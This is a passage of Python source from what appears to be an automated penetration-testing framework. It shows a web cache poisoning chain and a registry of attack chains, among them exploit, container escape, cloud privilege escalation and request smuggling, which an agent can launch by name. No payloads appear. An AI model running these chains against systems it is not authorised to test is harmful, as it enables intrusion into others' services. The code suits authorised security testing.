                "params_fn": lambda ctx: {
                    "url": ctx["target"],
                    "unkeyed_headers": ctx.get("unkeyed_headers", []),
                },
            },
        ]

    async def run(self, target: str, initial_context: Optional[Dict[str, Any]] = None) -> ChainResult:
        """Override run to use CachePoisoner directly."""
        from .cache_poisoner import CachePoisoner

        result = ChainResult(
            chain_name=self.CHAIN_NAME,
            target=target,
            status=ChainStatus.RUNNING,
        )
        ctx = dict(initial_context or {})
        ctx["target"] = target
        t0 = time.monotonic()

        try:
            poisoner = CachePoisoner(timeout=10.0)
            poison_result = await poisoner.run_full_test(target)

            # Step 1: detect_cache
            sr_detect = StepResult(
                step_name="detect_cache",
                tool_id="cache.detect",
                success=True,
                duration_s=0.0,
                stdout=(
                    f"Cache detected: {poison_result.cache_detected}. "
                    f"Headers: {poison_result.cache_detection.cache_headers if poison_result.cache_detection else {}}"
                ),
            )
            result.merge_step(sr_detect)

            # Step 2: detect_cdn
            sr_cdn = StepResult(
                step_name="detect_cdn",
                tool_id="cache.detect_cdn",
                success=True,
                duration_s=0.0,
                stdout=f"CDN: {poison_result.cdn_provider or 'unknown'}",
                context_out={"cdn_provider": poison_result.cdn_provider},
            )
            result.merge_step(sr_cdn)

            # Step 3: enumerate_unkeyed
            unkeyed_findings = []
            for uh in poison_result.unkeyed_headers:
                unkeyed_findings.append({
                    "source": "cache_poisoner",
                    "type": "unkeyed_header",
                    "header": uh.header,
                    "reflected_in": uh.reflected_in,
                    "evidence": uh.evidence,
                })
            sr_unkeyed = StepResult(
                step_name="enumerate_unkeyed",
                tool_id="cache.unkeyed_headers",
                success=True,
                duration_s=0.0,
                stdout=f"Found {len(poison_result.unkeyed_headers)} unkeyed headers",
                findings=unkeyed_findings,
                context_out={"unkeyed_headers": [uh.header for uh in poison_result.unkeyed_headers]},
            )
            result.merge_step(sr_unkeyed)

            # Step 4: poison_attempt
            poison_findings = []
            for pa in poison_result.poison_attempts:
                if pa.poisoned:
                    poison_findings.append({
                        "source": "cache_poisoner",
                        "type": "cache_poisoning",
                        "severity": "high",
                        "header": pa.header,
                        "value": pa.value,
                        "evidence": pa.evidence,
                    })
            sr_poison = StepResult(
                step_name="poison_attempt",
                tool_id="cache.poison_probe",
                success=True,
                duration_s=poison_result.duration_s,
                stdout=poison_result.summarize(),
                findings=poison_findings,
            )
            result.merge_step(sr_poison)

            # Param cloaking findings
            for pcr in poison_result.param_cloak_results:
                if pcr.differential_detected:
                    result.findings.append({
                        "source": "cache_poisoner",
                        "type": "param_cloaking",
                        "severity": "medium",
                        "technique": pcr.technique,
                        "evidence": pcr.evidence,
                    })

            failed = sum(1 for s in result.steps if not s.success)
            result.status = (
                ChainStatus.COMPLETED if failed == 0
                else ChainStatus.PARTIAL if result.findings
                else ChainStatus.FAILED
            )
            result.suggested_chains = self._suggest_follow_ons(result)

        except Exception as exc:
            logger.error("[cache_poison] chain error: %s", exc, exc_info=True)
            result.status = ChainStatus.FAILED
        finally:
            result.total_duration_s = time.monotonic() - t0

        return result

    def _suggest_follow_ons(self, result: ChainResult) -> List[str]:
        chains = []
        if result.findings:
            chains.append("exploit")
            chains.append("bypass")
        return chains


# ---------------------------------------------------------------------------
# Chain registry
# ---------------------------------------------------------------------------

CHAIN_REGISTRY: Dict[str, type] = {
    "recon":            ReconChain,
    "enum":             EnumChain,
    "exploit":          ExploitChain,
    "auth":             AuthChain,
    "bypass":           BypassChain,
    "cloud_privesc":    CloudPrivEscChain,
    "race_condition":   RaceConditionChain,
    "container_escape": ContainerEscapeChain,
    "smuggle":          SmuggleChain,
    "source_maps":      SourceMapChain,
    "behavioral_fuzz":  BehavioralFuzzChain,
    "auth_confusion":   AuthConfusionChain,
    "cache_poison":     CachePoisonChain,
}


def build_chain(
    name: str,
    executor,
    technique_graph=None,
    run_id: str = "",
    agent_id: str = "",
) -> BaseChain:
    """Instantiate a chain by name."""
    cls = CHAIN_REGISTRY.get(name)
    if cls is None:
        raise ValueError(f"unknown chain: {name!r}. Available: {list(CHAIN_REGISTRY)}")
    return cls(
        executor=executor,
        technique_graph=technique_graph,
        run_id=run_id,
        agent_id=agent_id,
    )
